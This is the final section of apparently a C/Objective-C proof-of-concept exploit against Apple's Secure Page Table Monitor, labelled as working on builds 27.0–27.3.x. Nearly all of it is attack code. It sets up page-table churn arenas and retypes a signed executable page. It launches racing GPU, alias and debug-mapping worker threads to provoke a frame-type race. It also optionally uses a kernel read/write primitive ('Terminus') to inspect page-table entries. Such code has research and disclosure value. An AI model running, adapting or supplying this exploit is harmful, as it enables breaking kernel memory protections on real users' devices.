    for (unsigned k = 0; k < FL_KRW_TWIG_MAX; k++) {
        uint64_t va = (uint64_t)(gPTBase + (size_t)k * gTwigSpan);
        uint64_t l3 = 0;
        if (fl_krw_find_leaf_table(va, NULL, &l3) && l3) {
            cur[k] = l3;
            if (gFLKRW.last_l3[k] && gFLKRW.last_l3[k] != l3)
                gFLKRW.l3_changes++;
            gFLKRW.last_l3[k] = l3;
            if (gFLKRW.fte_ready) {
                uint8_t t = 0;
                if (fl_krw_fte_read(l3, &t, NULL, NULL)) {
                    types[k] = t;
                    if (gFLKRW.last_l3_type[k] &&
                        gFLKRW.last_l3_type[k] != t)
                        gFLKRW.l3_type_changes++;
                    gFLKRW.last_l3_type[k] = t;
                }
            }
        }
    }
    fl_log("krw l3=[0x%llx,0x%llx,0x%llx,0x%llx] l3_changes=%u",
           cur[0], cur[1], cur[2], cur[3], gFLKRW.l3_changes);
    if (gFLKRW.fte_ready) {
        fl_log("krw fte fileType=0x%02x fileTypeChanges=%lu "
               "l3Types=[0x%02x,0x%02x,0x%02x,0x%02x] l3TypeChanges=%lu",
               gFLKRW.last_file_type < 0 ? 0xff : gFLKRW.last_file_type,
               gFLKRW.file_type_changes,
               types[0], types[1], types[2], types[3],
               gFLKRW.l3_type_changes);
    }
}

#else

static void fl_krw_start(void) { }
static void fl_krw_sample_twigs(void) { }
static void fl_krw_check_file_ptes(void) { }
static void fl_krw_probe_retype_paths(void) { }
static void fl_krw_probe_debug_retype(void) { }
static bool fl_krw_setup_debug_race(void) { return false; }
static void fl_krw_cleanup_debug_race(void) { }

#endif /* SPTM_FL_HAVE_TERMINUS */

static unsigned long fl_helper_total_iters(void)
{
    if (!gFL_HelperShared) return 0;
    unsigned long total = 0;
    for (int i = 0; i < 4; i++)
        total += atomic_load_explicit(&gFL_HelperShared->iters[i],
                                      memory_order_relaxed);
    return total;
}

// ---------------------------------------------------------------------------
// Entry point
// ---------------------------------------------------------------------------

int sptm_framelock_poc_run(sptm_fl_log_cb logger, int seconds)
{
    gFL_Logger = logger;
    atomic_store(&gFL_Stop, 0);
    atomic_store(&gFL_Anomalies, 0);
    for (int i = 0; i < 4; i++) atomic_store(&gFL_Iters[i], 0);
    for (int i = 0; i < 2; i++) {
        atomic_store(&gFL_FileStable[i], 0);
        atomic_store(&gFL_FileRxVa[i], 0);
        atomic_store(&gFL_FileRwVa[i], 0);
        atomic_store(&gFL_FileGen[i], 0);
    }
    gFL_PteChecks = 0;
    gFL_PteValid = 0;
    atomic_store(&gFL_FileMapErrLogged, 0);
    atomic_store(&gFL_NoCopyIters, 0);
    atomic_store(&gFL_NoCopyReclaims, 0);
    atomic_store(&gFL_NoCopyErrLogged, 0);
    atomic_store(&gFL_ReuseChecks, 0);
    atomic_store(&gFL_ReuseValid, 0);
    atomic_store(&gFL_ReuseL3Hits, 0);
    atomic_store(&gFL_ReuseDataHits, 0);
    atomic_store(&gFL_ReuseMissSlot, 0);
    atomic_store(&gFL_ReuseMissTwig, 0);
    atomic_store(&gFL_ReuseHitLogs, 0);
    atomic_store(&gFL_FileGpuIters, 0);
    atomic_store(&gFL_FileGpuErrLogged, 0);
    atomic_store(&gFL_DebugFaultIters, 0);
    atomic_store(&gFL_DebugPwriteIters, 0);
    atomic_store(&gFL_DebugGpuIters, 0);
    atomic_store(&gFL_DebugGpuErrLogged, 0);
    atomic_store(&gFL_DebugReady, 0);
    for (int i = 0; i < 16; i++) atomic_store(&gFL_GPUSlotBusy[i], 0);
    for (int i = 0; i < 2; i++) atomic_store(&gFL_GPUReclaimLock[i], 0);

    NSString *build = @"?";
    BOOL vuln = fl_version_is_vulnerable(&build);
    fl_log("SPTM frame-lock acquire/type PoC v20 (32MiB leaf-twig churn + "
           "KRW-controlled XNU_USER_DEBUG<->XNU_DEFAULT same-frame race + "
           "GPU pin/unpin + KRW FTE/PTE telemetry; live 27.0-27.3.x; "
           "fixed 27.4 beta)");
    fl_log("build=%s vulnerable-window=%s",
           build.UTF8String, vuln ? "YES" : "NO/unknown");
    if (gFL_HelperShared)
        fl_log("cross-pmap helper processes: %d (file retype + twig churn)",
               gFL_NHelpers);

    gPageSize = (size_t)getpagesize();
    if (gPageSize == 0) gPageSize = 0x4000;
    gTwigSpan = 2048u * gPageSize; // one leaf table = 2048 PTEs

    // Alias backing files (one per worker to avoid cross-worker false alarms).
    int fds[2] = {-1, -1};
    for (int k = 0; k < 2; k++) {
        NSString *tmpPath = [NSTemporaryDirectory()
            stringByAppendingPathComponent:@"sptm-fl-XXXXXX"];
        char *tmpl = strdup(tmpPath.fileSystemRepresentation);
        fds[k] = tmpl ? mkstemp(tmpl) : -1;
        if (fds[k] >= 0) unlink(tmpl);
        free(tmpl);
        if (fds[k] < 0) {
            fl_log("mkstemp failed errno=%d path=%s",
                   errno, tmpPath.UTF8String);
        } else {
            (void)ftruncate(fds[k], (off_t)gPageSize);
        }
    }
    struct alias_ctx actx0 = {
        .fd = fds[0], .bytes = (unsigned)gPageSize, .seed = 1
    };
    struct alias_ctx actx1 = {
        .fd = fds[1], .bytes = (unsigned)gPageSize, .seed = 3
    };

    // Reserve a twig-aligned VA arena for leaf-table churn workers:
    // twig 0/1 = two paired twig groups; twig 2/3 = IOSurface GPU reclaim;
    // twig 4/5 = controlled no-copy MTLBuffer reclaim twigs.
    const unsigned arenaTwigs = 6;
    gPTSpan = (size_t)arenaTwigs * gTwigSpan;
    void *rawArena = mmap(NULL, gPTSpan + gTwigSpan, PROT_NONE,
                          MAP_PRIVATE | MAP_ANON, -1, 0);
    if (rawArena == MAP_FAILED) {
        gPTBase = NULL;
        fl_log("twig arena reserve failed errno=%d", errno);
    } else {
        uintptr_t raw = (uintptr_t)rawArena;
        uintptr_t aligned =
            (raw + gTwigSpan - 1) & ~(uintptr_t)(gTwigSpan - 1);
        if (aligned > raw)
            munmap((void *)raw, aligned - raw);
        uintptr_t end = raw + gPTSpan + gTwigSpan;
        if (end > aligned + gPTSpan)
            munmap((void *)(aligned + gPTSpan),
                   end - (aligned + gPTSpan));
        gPTBase = (uint8_t *)aligned;
        fl_log("twig arena: base=%p twig=%zu KiB twigs=%u page=%zu",
               gPTBase, gTwigSpan / 1024u, arenaTwigs, gPageSize);
    }

    // Fixed VA arena for controlled no-copy MTLBuffer slots (8 per worker).
    gFL_GPUArena = mmap(NULL, 16u * gPageSize, PROT_NONE,
                        MAP_PRIVATE | MAP_ANON, -1, 0);
    if (gFL_GPUArena == MAP_FAILED) {
        gFL_GPUArena = NULL;
        fl_log("gpu slot arena reserve failed errno=%d", errno);
    } else {
        fl_log("gpu slot arena: base=%p slots=16 page=%zu",
               gFL_GPUArena, gPageSize);
    }

    // Find a signed __TEXT page for the RX/RW retype worker.
    NSString *exe = [NSBundle mainBundle].executablePath;
    if (!exe.length) {
        char pathBuf[PATH_MAX] = {0};
        if (_NSGetExecutablePath(pathBuf, (uint32_t[]){ sizeof(pathBuf) }) == 0)
            exe = [NSString stringWithUTF8String:pathBuf];
    }
    if (exe.length) {
        strlcpy(gFL_ExePath, exe.fileSystemRepresentation, sizeof(gFL_ExePath));
        gFL_SignedFileOff = fl_find_signed_page_offset(gFL_ExePath);
        if (gFL_SignedFileOff >= 0) {
            int tfd = open(gFL_ExePath, O_RDONLY);
            int rxOk = 0, rwOk = 0, rxErr = 0, rwErr = 0;
            if (tfd >= 0) {
                uint8_t *trx = mmap(NULL, gPageSize, PROT_READ | PROT_EXEC,
                                    MAP_PRIVATE, tfd, gFL_SignedFileOff);
                if (trx != MAP_FAILED) {
                    volatile uint8_t x = trx[0]; (void)x; rxOk = 1;
                    munmap(trx, gPageSize);
                } else rxErr = errno;
                uint8_t *trw = mmap(NULL, gPageSize, PROT_READ | PROT_WRITE,
                                    MAP_PRIVATE, tfd, gFL_SignedFileOff);
                if (trw != MAP_FAILED) {
                    volatile uint8_t x = trw[gPageSize / 2]; (void)x; rwOk = 1;
                    munmap(trw, gPageSize);
                } else rwErr = errno;
            }
            fl_log("signed file page: %s off=0x%llx rx=%s rw=%s",
                   gFL_ExePath, (unsigned long long)gFL_SignedFileOff,
                   rxOk ? "ok" : (rxErr ? strerror(rxErr) : "fail"),
                   rwOk ? "ok" : (rwErr ? strerror(rwErr) : "fail"));
            if (rxOk && rwOk && tfd >= 0) {
                gFL_SignedFileFd = tfd;
                atomic_store_explicit(&gFL_SignedFileReady, 1,
                                      memory_order_release);
            } else if (tfd >= 0) {
                close(tfd);
            }
        } else {
            fl_log("signed file page: no executable __TEXT page in %s",
                   gFL_ExePath);
        }
    } else {
        fl_log("signed file page: executable path unavailable");
    }

    // Optional read-only Terminus KRW page-table telemetry probe.
    fl_krw_start();
#if SPTM_FL_HAVE_TERMINUS
#if !SPTM_FRAMELOCK_SKIP_PROBES
    fl_krw_probe_retype_paths();
    fl_krw_probe_debug_retype();
#endif
    (void)fl_krw_setup_debug_race();
    if (gFLKRW.active && gPTBase) {
        uint8_t *probe = mmap(gPTBase, gPageSize, PROT_READ | PROT_WRITE,
                              MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        if (probe != MAP_FAILED) {
            const uint64_t marker = 0x46524d4c4f434b34ULL;
            *(volatile uint64_t *)(probe + 0x300) = marker;
            fl_barrier();
            (void)fl_krw_probe_address((uint64_t)(probe + 0x300), marker);
        }
        (void)mmap(gPTBase, gPageSize, PROT_NONE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        // The probe touched twig 0; twig workers will reuse it.
    }
#if !SPTM_FRAMELOCK_KEEP_TERMINUS
    if (gFLKRW.active) {
        fl_log("Terminus deinitialized before race (carrier-safe)");
        (void)krw_deinit();
        gFLKRW.active = 0;
    }
#endif
#endif

    gMTLDevice = MTLCreateSystemDefaultDevice();
    if (!gMTLDevice) fl_log("Metal device unavailable; GPU worker disabled");

    static struct fl_barrier twigBar[2];
    static struct fl_barrier fileBar;
    fl_barrier_init(&twigBar[0], 2);
    fl_barrier_init(&twigBar[1], 2);
    fl_barrier_init(&fileBar, 2);

    struct twig_ctx tctx[4] = {
        { .offset = 0,
          .seed = 2, .barrier = &twigBar[0] },
        { .offset = gPageSize,
          .seed = 4, .barrier = &twigBar[0] },
        { .offset = gTwigSpan,
          .seed = 6, .barrier = &twigBar[1] },
        { .offset = gTwigSpan + gPageSize,
          .seed = 8, .barrier = &twigBar[1] },
    };
    struct gpu_ctx gctx[2] = {
        { .index = 0, .reclaimOffset = 2u * gTwigSpan },
        { .index = 1, .reclaimOffset = 3u * gTwigSpan },
    };
    struct nocopy_ctx nctx[2] = { { .index = 0 }, { .index = 1 } };
    struct filegpu_ctx fgctx[2] = { { .index = 0 }, { .index = 1 } };
    struct file_ctx fctx[2] = {
        { .seed = 1, .index = 0, .fd = gFL_SignedFileFd,
          .barrier = &fileBar },
        { .seed = 2, .index = 1, .fd = gFL_SignedFileFd,
          .barrier = &fileBar },
    };

    if (gFL_HelperShared)
        atomic_store_explicit(&gFL_HelperShared->start, 1, memory_order_release);

    pthread_t threads[24];
    int nthreads = 0;
    pthread_create(&threads[nthreads++], NULL, alias_worker, &actx0);
    pthread_create(&threads[nthreads++], NULL, alias_worker, &actx1);
    if (gPTBase) {
        for (int k = 0; k < 4; k++)
            pthread_create(&threads[nthreads++], NULL, twig_worker,
                           &tctx[k]);
    }
    // The signed-page RX/RW read-fault workers were proven not to retype
    // (frameType stayed XNU_USER_EXEC), so they are not launched anymore.
    (void)fctx;
    if (gMTLDevice) {
        for (int k = 0; k < 2; k++)
            pthread_create(&threads[nthreads++], NULL, gpu_churn_worker,
                           &gctx[k]);
        if (gFL_GPUArena) {
            for (int k = 0; k < 2; k++)
                pthread_create(&threads[nthreads++], NULL, nocopy_gpu_worker,
                               &nctx[k]);
        }
        if (atomic_load_explicit(&gFL_DebugReady, memory_order_acquire)) {
            for (int k = 0; k < 2; k++)
                pthread_create(&threads[nthreads++], NULL, debug_fault_worker,
                               NULL);
            for (int k = 0; k < 2; k++)
                pthread_create(&threads[nthreads++], NULL, debug_pwrite_worker,
                               NULL);
            // v20 isolates fault/pwrite; GPU pin/unpin over the debug map is
            // re-enabled after the race is confirmed stable.
        }
        (void)fgctx;
    }

    int ticks = (seconds > 0 ? seconds : 1) * 10;
    for (int tick = 0; tick < ticks && !atomic_load(&gFL_Stop); tick++) {
        usleep(100000);
        fl_krw_check_file_ptes();
        if ((tick + 1) % 10 == 0) {
            fl_log("iters alias=%lu twig=%lu gpu=%lu nocopy=%lu reclaim=%lu "
                   "dfault=%lu dpwrite=%lu dgpu=%lu helpers=%lu "
                   "reuse=%lu/%lu l3hit=%lu datahit=%lu pte_ok=%lu/%lu "
                   "anomalies=%lu",
                   atomic_load(&gFL_Iters[0]), atomic_load(&gFL_Iters[1]),
                   atomic_load(&gFL_Iters[3]),
                   atomic_load(&gFL_NoCopyIters),
                   atomic_load(&gFL_NoCopyReclaims),
                   atomic_load(&gFL_DebugFaultIters),
                   atomic_load(&gFL_DebugPwriteIters),
                   atomic_load(&gFL_DebugGpuIters),
                   fl_helper_total_iters(),
                   atomic_load(&gFL_ReuseValid),
                   atomic_load(&gFL_ReuseChecks),
                   atomic_load(&gFL_ReuseL3Hits),
                   atomic_load(&gFL_ReuseDataHits),
                   gFL_PteValid, gFL_PteChecks,
                   atomic_load(&gFL_Anomalies));
            fl_krw_sample_twigs();
        }
    }

    atomic_store(&gFL_Stop, 1);
    if (gFL_HelperShared)
        atomic_store_explicit(&gFL_HelperShared->stop, 1, memory_order_release);
    for (int i = 0; i < nthreads; i++) pthread_join(threads[i], NULL);

    fl_krw_cleanup_debug_race();
    if (fds[0] >= 0) close(fds[0]);
    if (fds[1] >= 0) close(fds[1]);
    if (gFL_SignedFileFd >= 0) {
        close(gFL_SignedFileFd);
        gFL_SignedFileFd = -1;
    }
    if (gPTBase) munmap(gPTBase, gPTSpan);
    gPTBase = NULL;
    if (gFL_GPUArena) {
        munmap(gFL_GPUArena, 16u * gPageSize);
        gFL_GPUArena = NULL;
    }
    gMTLDevice = nil;

    unsigned long anomalies = atomic_load(&gFL_Anomalies);
    fl_log("done: alias=%lu twig=%lu gpu=%lu nocopy=%lu reclaim=%lu "
           "dfault=%lu dpwrite=%lu dgpu=%lu helpers=%lu reuse=%lu/%lu "
           "l3hit=%lu datahit=%lu miss_slot=%lu miss_twig=%lu anomalies=%lu",
           atomic_load(&gFL_Iters[0]), atomic_load(&gFL_Iters[1]),
           atomic_load(&gFL_Iters[3]),
           atomic_load(&gFL_NoCopyIters),
           atomic_load(&gFL_NoCopyReclaims),
           atomic_load(&gFL_DebugFaultIters),
           atomic_load(&gFL_DebugPwriteIters),
           atomic_load(&gFL_DebugGpuIters),
           fl_helper_total_iters(),
           atomic_load(&gFL_ReuseValid),
           atomic_load(&gFL_ReuseChecks),
           atomic_load(&gFL_ReuseL3Hits),
           atomic_load(&gFL_ReuseDataHits),
           atomic_load(&gFL_ReuseMissSlot),
           atomic_load(&gFL_ReuseMissTwig), anomalies);
    gFL_Logger = NULL;
    return (int)anomalies;
}

#ifdef SPTM_FRAMELOCK_STANDALONE
int main(int argc, char **argv)
{
    @autoreleasepool {
        int seconds = argc > 1 ? atoi(argv[1]) : 30;
        if (seconds <= 0) seconds = 30;
        return sptm_framelock_poc_run(NULL, seconds);
    }
}
#endif
